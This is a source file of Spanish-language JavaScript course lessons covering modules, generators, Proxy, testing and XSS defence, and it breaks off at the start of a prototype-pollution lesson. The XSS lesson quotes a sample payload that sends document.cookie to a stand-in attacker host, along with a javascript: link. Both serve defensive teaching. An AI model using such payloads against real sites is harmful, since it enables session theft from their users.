import type { Lesson } from "../../types";

/** JavaScript (formato guiado): lecciones 17–24. Ver docs/curriculum/javascript.md */
const lessons: Lesson[] = [
  {
    slug: "javascript-modulos-import-export",
    title: "Módulos: import y export",
    summary: "Divide tu programa en archivos con import y export, elige entre exportaciones con nombre y por defecto, y carga código solo cuando hace falta.",
    skillId: "javascript",
    level: "intermedio",
    minutes: 8,
    module: "Código que escala",
    objective: "dividir un programa en módulos ES, elegir entre exportaciones con nombre y por defecto, y cargar código bajo demanda con `import()`.",
    blocks: [
      {
        type: "p",
        text: "Tu tienda online vive en un solo archivo de 3.000 líneas. Para cambiar el cálculo de envío tienes que buscar entre funciones de pagos, de carrito y de emails. Dos personas tocan el mismo archivo y chocan. Y una función llamada `formatear` pisa a otra con el mismo nombre que alguien agregó más abajo.",
      },
      {
        type: "term",
        term: "Módulo",
        definition: "un archivo JavaScript con su propio espacio de nombres: lo que declaras adentro es privado, salvo lo que exportas a propósito.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Piensa en los locales de un centro comercial. Cada local tiene su depósito privado y una vidriera. Lo que está en la vidriera (lo exportado) cualquiera puede llevarlo; el depósito no se ve. Y dos locales pueden tener un producto con el mismo nombre sin confundirse.",
      },
      { type: "h2", text: "export e import" },
      {
        type: "code",
        lang: "js",
        code: `// envio.js
const TARIFA_BASE = 300;                     // privado del módulo
export function calcularEnvio(peso) {
  return peso * TARIFA_BASE;
}
export const ENVIO_GRATIS_DESDE = 50000;

// carrito.js
import { calcularEnvio, ENVIO_GRATIS_DESDE } from "./envio.js";
import { calcularEnvio as envioExpress } from "./express.js"; // renombrar

console.log(calcularEnvio(2)); // 600`,
      },
      {
        type: "p",
        text: "`export` pone algo en la vidriera; `import` lo trae, con el mismo nombre entre llaves. `TARIFA_BASE` no se exporta, así que ningún otro archivo puede tocarla. Si dos módulos exportan el mismo nombre, `as` te deja renombrar al importar. Este sistema se llama ES Modules, o ESM, y es el estándar en navegadores y en Node.",
      },
      {
        type: "term",
        term: "ESM (ES Modules)",
        definition: "el sistema oficial de módulos de JavaScript, con `import` y `export`. Funciona en navegadores y en Node.",
      },
      {
        type: "check",
        question: "En `envio.js`, `TARIFA_BASE` no tiene `export`. Desde `carrito.js` escribes `import { TARIFA_BASE } from \"./envio.js\"`. ¿Qué pasa?",
        options: [
          "Funciona: todo lo de un archivo se puede importar.",
          "Falla: solo se puede importar lo que el módulo exporta.",
          "Importa `undefined` sin avisar, y el error aparece recién al usarlo.",
        ],
        answer: 1,
        explanation: "Lo no exportado es privado del módulo. El navegador o Node rechazan el import con un error de sintaxis porque ese nombre no está en la vidriera. Así cada módulo decide qué comparte.",
      },
      { type: "h2", text: "Con nombre o por defecto" },
      {
        type: "compare",
        caption: "Dos formas de exportar",
        columns: ["Exportación con nombre", "Exportación por defecto"],
        rows: [
          { label: "Cómo se escribe", values: ["`export function calcular…`", "`export default function…`"] },
          { label: "Cómo se importa", values: ["`import { calcular } from …`", "`import loQueQuieras from …`"] },
          { label: "Cuántas por archivo", values: ["Todas las que quieras", "Una sola"] },
          { label: "Ventaja", values: ["El nombre es el mismo en todo el proyecto", "Lo piden algunos frameworks"] },
        ],
      },
      {
        type: "p",
        text: "Muchos equipos prefieren las exportaciones con nombre: si renombras la función, el editor encuentra todos los usos, y nadie la importa con un nombre distinto en cada archivo. Usa `default` cuando una herramienta o framework lo pida, como pasa con las páginas de algunos frameworks web.",
      },
      { type: "h2", text: "Cargar código solo cuando hace falta" },
      {
        type: "code",
        lang: "js",
        code: `botonExportar.addEventListener("click", async () => {
  // La librería de PDF pesa mucho: se descarga recién con el clic
  const { generarPdf } = await import("./pdf.js");
  generarPdf(reporte);
});`,
      },
      {
        type: "term",
        term: "Import dinámico",
        definition: "`import(\"./archivo.js\")` usado como función: carga el módulo en el momento en que se ejecuta y devuelve una promesa.",
      },
      {
        type: "p",
        text: "Un módulo se ejecuta una sola vez, la primera vez que alguien lo importa; los demás reciben la misma copia. Por eso sirve para compartir, por ejemplo, un único cliente de base de datos. También por eso el código suelto en el nivel superior de un módulo debe ser mínimo: corre apenas se importa.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "En Node, los archivos `.js` se tratan como ESM si el `package.json` tiene `\"type\": \"module\"`. Además, las rutas relativas llevan la extensión: `./envio.js`, no `./envio`. Vas a ver también el sistema viejo, CommonJS, con `require()` y `module.exports`: aparece en mucho código existente, pero en proyectos nuevos usa ESM.",
      },
      {
        type: "try",
        prompt: "Tu app tiene un editor de imágenes que usa el 5 % de las personas y pesa tanto como todo el resto de la app. ¿Cómo lo cargarías? ¿Qué gana la persona que nunca lo abre?",
        answer: "Con import dinámico: `const editor = await import(\"./editor.js\")` cuando alguien toca «Editar imagen». El 95 % que nunca lo abre no lo descarga, así que la app carga más rápido para ellos. El 5 % espera un momento extra la primera vez; puedes mostrar un «cargando» mientras tanto.",
      },
      {
        type: "check",
        question: "Dos módulos distintos hacen `import { db } from \"./db.js\"`, y `db.js` crea la conexión en su nivel superior. ¿Cuántas conexiones se crean?",
        options: [
          "Dos, una por cada archivo que hace el `import`, porque cada uno ejecuta `db.js` de nuevo.",
          "Una: el módulo se ejecuta la primera vez y los dos reciben la misma.",
          "Ninguna, hasta que se llame a una función.",
        ],
        answer: 1,
        explanation: "Los módulos se evalúan una sola vez y se guardan. Todo import posterior recibe la misma instancia. Es una forma natural de compartir un recurso único, y un motivo para no poner efectos pesados en el nivel superior sin pensarlo.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Ya organizas tu código en piezas. En la próxima lección vas a ver cómo procesar datos enormes, o incluso infinitos, de a un elemento por vez, sin cargarlos enteros en memoria: iteradores y generadores.",
      },
    ],
    keyTakeaways: [
      "Cada módulo tiene su propio espacio: solo lo exportado se puede importar.",
      "Prefiere exportaciones con nombre; usa `default` cuando una herramienta lo pida.",
      "`import()` carga código bajo demanda y devuelve una promesa.",
      "Un módulo se ejecuta una sola vez; en Node, usa `\"type\": \"module\"` y extensiones en las rutas.",
    ],
  },
  {
    slug: "javascript-iteradores-y-generadores",
    title: "Iteradores y generadores",
    summary: "Produce datos de a uno con generadores, encadena transformaciones perezosas sin arrays intermedios y recorre flujos asíncronos con for await.",
    skillId: "javascript",
    level: "intermedio",
    minutes: 9,
    module: "Código que escala",
    objective: "escribir un generador que produzca datos de a uno y encadenar transformaciones perezosas sin crear arrays intermedios.",
    blocks: [
      {
        type: "p",
        text: "Tienes que revisar un archivo de registros de 5 GB y encontrar los 10 primeros errores. Si lo cargas entero en un array para después hacer `filter` y `slice`, tu programa se queda sin memoria antes de empezar. Lo sensato es leer una línea, revisarla, y parar en cuanto tengas los 10.",
      },
      {
        type: "term",
        term: "Iterador",
        definition: "un objeto que entrega elementos de a uno cada vez que le pides el siguiente con `next()`, y avisa cuando ya no hay más.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Un array es una bandeja con todas las empanadas ya hechas. Un iterador es la cocinera que hace una empanada cada vez que le pides otra. Si solo te comes tres, nunca se hicieron las demás. Eso es ser perezoso: no hacer trabajo hasta que alguien lo pide.",
      },
      { type: "h2", text: "Generadores: iteradores fáciles" },
      {
        type: "code",
        lang: "js",
        code: `function* numerosDeTicket(desde) {
  let n = desde;
  while (true) {        // infinito, pero no se cuelga
    yield n;            // entrega n y se pausa aquí
    n++;
  }
}

const tickets = numerosDeTicket(100);
console.log(tickets.next()); // { value: 100, done: false }
console.log(tickets.next()); // { value: 101, done: false }
for (const t of numerosDeTicket(1)) {
  if (t > 3) break;     // pide 1, 2, 3, 4 y corta
  console.log(t);
}`,
      },
      {
        type: "term",
        term: "Generador",
        definition: "una función escrita con `function*` que entrega valores con `yield` y se pausa entre uno y otro. Llamarla devuelve un iterador.",
      },
      {
        type: "p",
        text: "El asterisco de `function*` marca un generador. Llamarlo no ejecuta nada todavía: devuelve un iterador. Cada `next()` corre el código hasta el siguiente `yield`, entrega ese valor y se pausa ahí. Por eso un `while (true)` no se cuelga: solo avanza cuando alguien pide otro valor. `for...of` llama a `next()` por ti.",
      },
      {
        type: "check",
        question: "Haces `const g = numerosDeTicket(100);` y no llamas a nada más. ¿Cuántas veces se ejecutó el `while`?",
        options: [
          "Infinitas: el programa se cuelga en esa línea, porque el bucle nunca termina.",
          "Ninguna: un generador no corre hasta que le pides el primer valor.",
          "Una, hasta llegar al primer `yield`, donde se detiene.",
        ],
        answer: 1,
        explanation: "Llamar a un generador solo prepara el iterador. El código empieza a correr con el primer `next()` (o el primer ciclo de un `for...of`) y se detiene en cada `yield`.",
      },
      { type: "h2", text: "Cadenas perezosas" },
      {
        type: "code",
        lang: "js",
        code: `function* lineas(texto) {
  for (const linea of texto.split("\\n")) yield linea;
}

const primerosErrores = lineas(registro)
  .filter((l) => l.includes("ERROR"))
  .map((l) => l.slice(0, 80))
  .take(10)
  .toArray();`,
        caption: "Los iteradores tienen filter, map y take propios: procesan de a un elemento, no listas enteras.",
      },
      {
        type: "p",
        text: "Los iteradores modernos traen métodos parecidos a los de los arrays: `map`, `filter`, `take`, `drop` y `toArray`. La diferencia es que trabajan de a un elemento: cada línea pasa por el filtro, la transformación y el conteo antes de leer la siguiente. Cuando `take(10)` junta diez, se deja de leer. Estos métodos llegaron al lenguaje en 2025 y ya están en los navegadores actuales y en Node.",
      },
      {
        type: "term",
        term: "Evaluación perezosa",
        definition: "calcular cada valor recién cuando alguien lo necesita, en lugar de calcular todo por adelantado.",
      },
      {
        type: "compare",
        caption: "Buscar los 10 primeros errores en un millón de líneas",
        columns: ["Con arrays", "Con iteradores"],
        rows: [
          { label: "Memoria", values: ["Arrays intermedios del tamaño del archivo", "Una línea por vez"] },
          { label: "Trabajo", values: ["Filtra el millón entero y después corta", "Para al encontrar el décimo"] },
          { label: "Cuándo conviene", values: ["Listas chicas que ya están en memoria", "Datos enormes, infinitos o que llegan de a poco"] },
        ],
      },
      { type: "h2", text: "Datos que llegan de a poco: for await" },
      {
        type: "p",
        text: "A veces cada elemento tarda: páginas de una API, trozos de un archivo que se descarga. Para eso existen los generadores asíncronos, `async function*`, que pueden hacer `await` adentro, y el bucle `for await...of`, que espera cada valor antes de seguir.",
      },
      {
        type: "try",
        prompt: "Una API devuelve clientes de a 100 por página, con un campo `siguiente` que vale `null` en la última. Describe un generador asíncrono `todosLosClientes()` que entregue clientes de a uno.",
        answer: "`async function* todosLosClientes() { let url = \"/api/clientes\"; while (url) { const pagina = await (await fetch(url)).json(); yield* pagina.items; url = pagina.siguiente; } }` Quien lo use escribe `for await (const c of todosLosClientes())` y puede hacer `break` cuando quiera: las páginas que no necesita nunca se piden. `yield*` entrega uno por uno los elementos de una lista.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Un iterador se consume una sola vez. Si lo recorres con `for...of` y después intentas recorrerlo otra vez, no entrega nada. Si necesitas recorrer los datos dos veces, guárdalos en un array con `toArray()` o vuelve a llamar al generador.",
      },
      {
        type: "check",
        question: "¿Para cuál de estos casos un generador aporta más que un array?",
        options: [
          "Ordenar los 30 productos de un carrito por precio antes de mostrarlos.",
          "Recorrer las filas de un archivo de varios GB hasta encontrar una que cumpla una condición.",
          "Guardar la lista de los 5 últimos pedidos para mostrarlos en pantalla cada vez que alguien entra.",
        ],
        answer: 1,
        explanation: "Ordenar necesita todos los datos a la vez, y 30 o 5 elementos caben de sobra en memoria. Con un archivo enorme, el generador lee de a una fila y puede parar apenas encuentra lo que busca.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Los generadores cambian cómo se recorre un objeto. En la próxima lección vas a ver una herramienta todavía más poderosa: `Proxy`, que permite interceptar cualquier lectura o escritura de un objeto.",
      },
    ],
    keyTakeaways: [
      "Un iterador entrega elementos de a uno con `next()`; `for...of` lo recorre por ti.",
      "Un generador (`function*`) entrega valores con `yield` y se pausa entre uno y otro.",
      "Los métodos de iteradores (`filter`, `map`, `take`, `toArray`) procesan de a un elemento y paran a tiempo.",
      "Para datos que llegan de a poco, usa `async function*` y `for await...of`.",
    ],
    practice: ["javascript-generadores-perezosos"],
  },
  {
    slug: "javascript-proxy-reflect-y-metaprogramacion",
    title: "Proxy y Reflect: interceptar objetos",
    summary: "Intercepta lecturas y escrituras de un objeto con Proxy y Reflect, entiende cómo Vue logra la reactividad y cuándo no conviene usarlo.",
    skillId: "javascript",
    level: "avanzado",
    minutes: 8,
    module: "Código que escala",
    objective: "leer un `Proxy` con trampas `get` y `set`, y explicar cómo lo usan frameworks como Vue para actualizar la pantalla sola.",
    blocks: [
      {
        type: "p",
        text: "En Vue escribes `estado.contador++` y el número en pantalla se actualiza solo. No llamaste a ninguna función de «redibujar». ¿Cómo se enteró Vue de que cambiaste una propiedad? La respuesta es que tu objeto no era un objeto común: estaba envuelto en un intermediario que vigila cada cambio.",
      },
      {
        type: "term",
        term: "Metaprogramación",
        definition: "escribir código que cambia cómo se comporta el propio lenguaje, por ejemplo qué pasa cuando alguien lee o escribe una propiedad.",
      },
      {
        type: "term",
        term: "Proxy",
        definition: "un objeto que envuelve a otro y puede interceptar las operaciones que se hacen sobre él: leer, escribir, borrar, preguntar si una propiedad existe…",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Un Proxy es como una recepcionista frente a una oficina. Todo pedido pasa por ella: puede anotarlo, rechazarlo o dejarlo pasar tal cual. Quien llega ni se entera de que no habló directo con la oficina.",
      },
      { type: "h2", text: "Trampas: qué se intercepta" },
      {
        type: "code",
        lang: "js",
        code: `const producto = { nombre: "Mate", stock: 5 };

const vigilado = new Proxy(producto, {
  get(objetivo, clave, receptor) {
    console.log(\`leyendo \${String(clave)}\`);
    return Reflect.get(objetivo, clave, receptor);
  },
  set(objetivo, clave, valor, receptor) {
    if (clave === "stock" && valor < 0) throw new RangeError("Stock negativo");
    return Reflect.set(objetivo, clave, valor, receptor);
  },
});
vigilado.stock = 3;    // pasa por set
vigilado.stock;        // "leyendo stock"
vigilado.stock = -1;   // RangeError`,
      },
      {
        type: "term",
        term: "Trampa (trap)",
        definition: "cada función del Proxy que intercepta una operación: `get` para leer, `set` para escribir, `has` para `in`, `deleteProperty` para `delete`.",
      },
      {
        type: "p",
        text: "El segundo argumento de `new Proxy` es el «manejador», con las trampas. `get` corre en cada lectura y `set` en cada escritura. Aquí `set` impide un stock negativo. Las operaciones que no tienen trampa pasan directo al objeto original.",
      },
      {
        type: "term",
        term: "Reflect",
        definition: "un objeto con funciones que hacen la operación «normal»: `Reflect.get` lee como lo haría JavaScript, `Reflect.set` escribe como lo haría JavaScript.",
      },
      {
        type: "check",
        question: "En la trampa `set`, ¿por qué se llama a `Reflect.set(...)` al final?",
        options: [
          "Para que la escritura ocurra de verdad: sin eso, el valor nunca llega al objeto original.",
          "Para pintar la pantalla con el valor nuevo, porque el Proxy no avisa a la interfaz.",
          "Porque las trampas no pueden devolver nada, y `Reflect.set` se encarga de eso.",
        ],
        answer: 0,
        explanation: "La trampa reemplaza el comportamiento normal. Si solo validas y no escribes, el objeto no cambia. `Reflect.set` hace la escritura normal y devuelve `true` si salió bien, que es lo que `set` debe devolver.",
      },
      { type: "h2", text: "La reactividad en 12 líneas" },
      {
        type: "code",
        lang: "js",
        code: `function reactivo(objeto, alCambiar) {
  return new Proxy(objeto, {
    set(objetivo, clave, valor, receptor) {
      const anterior = objetivo[clave];
      const ok = Reflect.set(objetivo, clave, valor, receptor);
      if (ok && anterior !== valor) alCambiar(clave, valor);
      return ok;
    },
  });
}

const estado = reactivo({ contador: 0 }, (k, v) => pintar(k, v));
estado.contador++;     // llama a pintar("contador", 1)`,
        caption: "Una versión mínima de la idea que usa Vue: cada escritura avisa a quien tiene que redibujar.",
      },
      {
        type: "p",
        text: "Vue hace algo mucho más completo: en `get` anota qué partes de la pantalla leyeron cada propiedad y en `set` avisa solo a esas. Pero la base es esta. Otros usos reales: validar objetos de configuración, registrar accesos para depurar o crear objetos «falsos» en los tests.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Un Proxy no es gratis ni invisible. Cada operación pasa por una función, así que es más lento que un objeto común en código muy repetido. Y el proxy es otro objeto: `vigilado === producto` da `false`. Los campos `#privados` de una clase tampoco funcionan a través de un proxy.",
      },
      {
        type: "try",
        prompt: "Quieres que leer una propiedad que no existe en tu objeto de configuración lance un error en lugar de devolver `undefined`, para detectar errores de tipeo como `config.prot`. ¿Qué trampa usas y qué chequea?",
        answer: "La trampa `get`: `get(o, k, r) { if (!(k in o)) throw new Error(\`Config desconocida: \${String(k)}\`); return Reflect.get(o, k, r); }`. Así `config.prot` falla en el acto en vez de propagar un `undefined` que rompe algo mucho más adelante.",
      },
      {
        type: "check",
        question: "Tu equipo quiere envolver con un Proxy cada objeto de una lista de un millón de puntos que se recalculan 60 veces por segundo, solo para registrar lecturas. ¿Qué le dirías?",
        options: [
          "Buena idea: el Proxy no tiene costo, porque el motor lo optimiza exactamente igual que un objeto común.",
          "Mala idea en ese caso: cada lectura pasa por una función extra, y en código tan repetido se nota.",
          "Imposible: un Proxy solo envuelve objetos pequeños, y una lista de un millón no entra.",
        ],
        answer: 1,
        explanation: "El Proxy suma una llamada en cada operación. Para configuración o estado de la interfaz es despreciable; en un cálculo que repite millones de lecturas por segundo, puede volverse el cuello de botella.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Con esto terminaste el lenguaje en sí. El último módulo es sobre trabajar en un equipo real: cómo probar tu código, protegerlo, hacerlo rápido y llevarlo a producción. Empezamos por los tests.",
      },
    ],
    keyTakeaways: [
      "Un `Proxy` envuelve un objeto y sus trampas (`get`, `set`, …) interceptan operaciones.",
      "Dentro de una trampa, usa `Reflect` para hacer la operación normal.",
      "Frameworks como Vue usan proxies para saber qué cambió y redibujar solo eso.",
      "Un proxy tiene costo y es otro objeto: úsalo donde aporte, no en código muy repetido.",
    ],
  },
  {
    slug: "javascript-testing-vitest-y-node-test",
    title: "Testing con Vitest y node:test",
    summary: "Escribe tests unitarios con Vitest o node:test, controla el reloj con tiempo falso y evita los tests asíncronos que pasan aunque el código esté roto.",
    skillId: "javascript",
    level: "avanzado",
    minutes: 9,
    module: "En producción",
    objective: "escribir tests unitarios con Vitest o `node:test`, simular el reloj y evitar tests asíncronos que pasan siempre.",
    blocks: [
      {
        type: "p",
        text: "Cambias la función de descuentos para agregar un cupón nuevo. Funciona con el cupón nuevo. Lo que no notaste es que los pedidos sin cupón ahora cobran el envío dos veces. Lo descubre un cliente enojado una semana después. Un test que revisara ese caso te habría avisado en un segundo.",
      },
      {
        type: "term",
        term: "Test unitario",
        definition: "un programa corto que ejecuta una función con datos conocidos y verifica que el resultado sea el esperado. Corre en milisegundos.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Los tests son como el control de calidad de una panadería: antes de vender, alguien prueba un pan de cada tanda. No garantiza que todos salgan perfectos, pero si cambiaste la receta y algo salió mal, te enteras antes de que llegue al cliente.",
      },
      { type: "h2", text: "Tu primer test con Vitest" },
      {
        type: "code",
        lang: "js",
        code: `// carrito.test.js
import { describe, it, expect } from "vitest";
import { calcularTotal } from "./carrito.js";

describe("calcularTotal", () => {
  it("suma precio por cantidad", () => {
    const items = [{ precio: 100, cantidad: 2 }, { precio: 50, cantidad: 1 }];
    expect(calcularTotal(items)).toBe(250);
  });

  it("rechaza cantidades negativas", () => {
    expect(() => calcularTotal([{ precio: 10, cantidad: -1 }])).toThrow(RangeError);
  });
});`,
      },
      {
        type: "p",
        text: "Vitest es la herramienta de tests más usada en proyectos JavaScript modernos. `describe` agrupa tests, `it` define uno con un nombre que se lee como una frase y `expect(...).toBe(...)` es la verificación. Lo corres con `npx vitest`, que vuelve a ejecutar los tests cada vez que guardas.",
      },
      {
        type: "term",
        term: "Aserción",
        definition: "la línea del test que verifica algo, como `expect(total).toBe(250)`. Si no se cumple, el test falla y te dice qué esperaba y qué obtuvo.",
      },
      {
        type: "p",
        text: "Cada test sigue tres pasos: preparar los datos, ejecutar la función y verificar el resultado. Si no quieres instalar nada, Node trae su propio corredor: importas `test` de `node:test` y `assert` de `node:assert/strict`, y ejecutas `node --test`. La estructura es casi idéntica.",
      },
      {
        type: "check",
        question: "¿Cuál de estos nombres de test es más útil cuando falla en el servidor de pruebas automáticas a las 3 de la mañana?",
        options: [
          "`it(\"test 1 del módulo de envíos, caso general\")`",
          "`it(\"funciona bien con todos los pedidos\")`",
          "`it(\"no cobra envío en pedidos de más de 50.000\")`",
        ],
        answer: 2,
        explanation: "Cuando un test falla, su nombre es lo primero que ves. Un nombre que describe el comportamiento te dice qué se rompió sin abrir el código.",
      },
      { type: "h2", text: "El reloj y la red: dobles de prueba" },
      {
        type: "code",
        lang: "js",
        code: `import { it, expect, vi, afterEach } from "vitest";
import { crearSesion } from "./sesion.js";

afterEach(() => vi.useRealTimers());

it("expira tras 15 minutos sin actividad", () => {
  vi.useFakeTimers();
  const sesion = crearSesion();
  vi.advanceTimersByTime(15 * 60 * 1000);   // 15 minutos en un instante
  expect(sesion.activa).toBe(false);
});`,
        caption: "Con tiempo falso, un test de 15 minutos dura milisegundos y da siempre lo mismo.",
      },
      {
        type: "term",
        term: "Mock (doble de prueba)",
        definition: "un reemplazo falso de algo lento o impredecible, como el reloj, la red o el azar, para que el test sea rápido y repetible.",
      },
      {
        type: "p",
        text: "Usa dobles solo en los bordes: la red, el reloj, el azar. Si reemplazas cada función interna, tus tests verifican cómo está escrito el código y no qué hace, y se rompen con cada cambio inofensivo. Para pedidos HTTP en el front, una herramienta como MSW intercepta la red sin tocar tu código.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Un test asíncrono debe esperar su promesa. `it(\"guarda\", () => { guardar().then((r) => expect(r.ok).toBe(true)); })` termina antes de que corra la verificación y pasa siempre, aunque `guardar` esté rota. Escribe `async () => { const r = await guardar(); expect(r.ok).toBe(true); }`.",
      },
      {
        type: "try",
        prompt: "Tienes `function saludoSegunHora() { const h = new Date().getHours(); return h < 12 ? \"Buen día\" : \"Buenas tardes\"; }`. ¿Por qué es difícil de probar y cómo la cambiarías para que sea fácil?",
        answer: "Depende del reloj real: el test da distinto según la hora en que corre. Opción simple: recibir la hora como parámetro, `saludoSegunHora(h = new Date().getHours())`, y en el test pasar 9 y 15. Otra opción es usar `vi.useFakeTimers()` con `vi.setSystemTime(...)`. Las funciones que reciben sus datos se prueban sin trucos.",
      },
      {
        type: "check",
        question: "Un test falla una vez cada veinte ejecuciones, sin que nadie toque el código. El equipo empieza a ignorarlo. ¿Qué conviene hacer?",
        options: [
          "Dejarlo: falla poco, y si se vuelve a correr el pipeline casi siempre pasa.",
          "Buscar de qué depende (reloj real, orden de los tests, red, datos compartidos) y quitar esa dependencia.",
          "Configurarlo para que se reintente solo hasta pasar, así el pipeline deja de fallar por ese test.",
        ],
        answer: 1,
        explanation: "Un test inestable enseña al equipo a ignorar fallas, y un día ignoran una real. Las causas típicas son el reloj, la red, el orden y el estado compartido: se arreglan con tiempo falso, datos propios por test y dobles en los bordes.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Tus tests verifican que el código haga lo correcto con datos normales. Pero ¿qué pasa si alguien envía datos pensados para atacarte? Las dos próximas lecciones cubren los ataques más comunes contra JavaScript, empezando por XSS.",
      },
    ],
    keyTakeaways: [
      "Un test unitario ejecuta una función con datos conocidos y verifica el resultado con una aserción.",
      "Vitest (`npx vitest`) y `node:test` (`node --test`) cubren los tests unitarios modernos.",
      "Usa dobles solo en los bordes: reloj, red y azar; el tiempo falso hace tests rápidos y repetibles.",
      "Espera siempre las promesas en tests asíncronos y elimina los tests inestables.",
    ],
  },
  {
    slug: "javascript-seguridad-xss",
    title: "Seguridad: XSS y cómo mostrar datos sin riesgo",
    summary: "Qué es un ataque XSS, por qué innerHTML con datos de usuarios es peligroso y cómo mostrar texto ajeno de forma segura, con frameworks y CSP.",
    skillId: "javascript",
    level: "avanzado",
    minutes: 8,
    module: "En producción",
    objective: "mostrar en una página texto escrito por usuarios sin abrir la puerta a un ataque XSS.",
    blocks: [
      {
        type: "p",
        text: "Tu sitio de reseñas muestra los comentarios de los clientes. Alguien escribe como comentario: `<img src=x onerror=\"fetch('https://malo.com?c='+document.cookie)\">`. Tu código lo inserta en la página tal cual. Desde ese momento, a cada persona que abre la reseña se le ejecuta el código del atacante.",
      },
      {
        type: "term",
        term: "XSS (Cross-Site Scripting)",
        definition: "un ataque en el que un dato escrito por alguien se interpreta como código en la página de otra persona, y se ejecuta con sus permisos.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es como un buzón de sugerencias en el que alguien deja un papel que dice «empleado: abre la caja fuerte y deja el dinero en la puerta». Si el empleado lee las sugerencias como órdenes en lugar de como texto, el problema no es el papel: es cómo se lee.",
      },
      { type: "h2", text: "El problema: tratar datos como HTML" },
      {
        type: "code",
        lang: "js",
        code: `const comentario = datosDelServidor.texto; // lo escribió un usuario

// ✘ Peligroso: el navegador interpreta el texto como HTML
lista.innerHTML += \`<li>\${comentario}</li>\`;

// ✔ Seguro: textContent siempre lo trata como texto
const li = document.createElement("li");
li.textContent = comentario;
lista.append(li);`,
      },
      {
        type: "p",
        text: "`innerHTML` convierte el texto en elementos de la página, así que una etiqueta `<img>` con `onerror` se vuelve una imagen real que ejecuta código. `textContent` muestra los caracteres tal cual: la persona ve la etiqueta escrita como texto, letra por letra, sin que nada se ejecute.",
      },
      {
        type: "term",
        term: "Escapar",
        definition: "convertir los caracteres especiales de un texto (como `<` y `>`) para que se muestren como letras y no se interpreten como código.",
      },
      {
        type: "check",
        question: "Un compañero dice: «el comentario viene de nuestra propia base de datos, así que es seguro usar `innerHTML`». ¿Qué le respondes?",
        options: [
          "Tiene razón: lo que viene de nuestra base ya pasó por nuestro propio backend, así que es confiable y se puede usar tal cual.",
          "No: lo escribió un usuario. Pasar por tu base no lo vuelve confiable; hay que mostrarlo como texto.",
          "Tiene razón si la base es PostgreSQL, porque escapa el HTML al guardar.",
        ],
        answer: 1,
        explanation: "El origen real del dato es quien lo escribió, no dónde está guardado. Todo lo que alguna vez escribió un usuario se trata como texto no confiable al mostrarlo, sin importar cuántos sistemas atravesó.",
      },
      { type: "h2", text: "Frameworks, HTML permitido y CSP" },
      {
        type: "p",
        text: "React, Vue, Svelte y Angular escapan automáticamente lo que pones entre llaves: por eso protegen bastante. Pero todos tienen una salida de emergencia para insertar HTML crudo, como `dangerouslySetInnerHTML` en React o `v-html` en Vue. Cada vez que veas una de esas, revisa de dónde viene el dato.",
      },
      {
        type: "p",
        text: "Si de verdad necesitas permitir algo de formato, como negritas en un comentario, pasa el HTML por un sanitizador mantenido, como DOMPurify, que quita lo peligroso y deja lo inofensivo. Nunca escribas tu propio filtro con expresiones regulares: los atacantes conocen cientos de variantes.",
      },
      {
        type: "term",
        term: "CSP (Content Security Policy)",
        definition: "una regla que el servidor envía al navegador diciendo de dónde se puede cargar y ejecutar código. Si se cuela un script no permitido, el navegador lo bloquea.",
      },
      {
        type: "compare",
        caption: "Capas de defensa contra XSS",
        columns: ["Qué hace", "Si falla"],
        rows: [
          { label: "`textContent` o el escapado del framework", values: ["Muestra datos como texto", "Es la defensa principal: nunca la omitas"] },
          { label: "Sanitizador (DOMPurify)", values: ["Limpia HTML que sí debes permitir", "Solo si necesitas formato"] },
          { label: "CSP", values: ["Bloquea scripts no autorizados", "Red de seguridad si algo se coló"] },
          { label: "Cookies `HttpOnly`", values: ["El código de la página no puede leerlas", "Limita lo que roba un XSS"] },
        ],
      },
      {
        type: "callout",
        tone: "warning",
        text: "Los enlaces también son una puerta: un `href` con `javascript:alert(1)` ejecuta código al hacer clic. Si armas enlaces con URLs que escribió un usuario, verifica con `new URL(texto)` que el protocolo sea `http:` o `https:` antes de usarlas.",
      },
      {
        type: "try",
        prompt: "Revisa este código: `perfil.innerHTML = \"<h2>Hola, \" + usuario.nombre + \"</h2>\"`. ¿Es vulnerable? ¿Cómo lo reescribes?",
        answer: "Sí: si el nombre contiene HTML, se ejecuta. Reescrito: `const h2 = document.createElement(\"h2\"); h2.textContent = \"Hola, \" + usuario.nombre; perfil.replaceChildren(h2);`. La estructura (el `h2`) la pones tú con código; el dato del usuario entra solo como texto.",
      },
      {
        type: "check",
        question: "En una app de React ves `<div dangerouslySetInnerHTML={{ __html: post.cuerpo }} />`, donde `cuerpo` lo escribe cualquier usuario. ¿Qué haces?",
        options: [
          "Nada: React escapa todo automáticamente, también lo que pasa por `dangerouslySetInnerHTML`.",
          "Mostrarlo como texto normal con `{post.cuerpo}` o, si hace falta formato, sanitizarlo con DOMPurify antes.",
          "Agregar una Content Security Policy estricta y dejar el código igual, porque eso ya bloquea el ataque.",
        ],
        answer: 1,
        explanation: "`dangerouslySetInnerHTML` es justamente la salida que saltea el escapado de React. La CSP ayuda como red de seguridad, pero no reemplaza mostrar el dato como texto o sanitizarlo.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "XSS ataca la página. El próximo ataque es propio de JavaScript y ataca a todos tus objetos a la vez: prototype pollution. Ahí vas a usar lo que aprendiste de la cadena de prototipos.",
      },
    ],
    keyTakeaways: [
      "XSS ocurre cuando un dato de un usuario se interpreta como código en la página de otra persona.",
      "Muestra datos ajenos con `textContent` o con el escapado de tu framework, nunca con `innerHTML`.",
      "Si necesitas permitir HTML, usa un sanitizador mantenido como DOMPurify.",
      "CSP y cookies `HttpOnly` limitan el daño si algo se cuela, pero no reemplazan escapar.",
    ],
  },
  {
    slug: "javascript-seguridad-prototype-pollution",
    title: "Seguridad: prototype pollution y eval",
    summary: "Cómo una clave __proto__ en un JSON puede volver admin a todos tus usuarios, cómo escribir un merge seguro y por qué nunca evaluar datos ajenos.",
    skillId: "javascript",
    level: "avanzado",
    minutes: 8,
    module: "En producción",
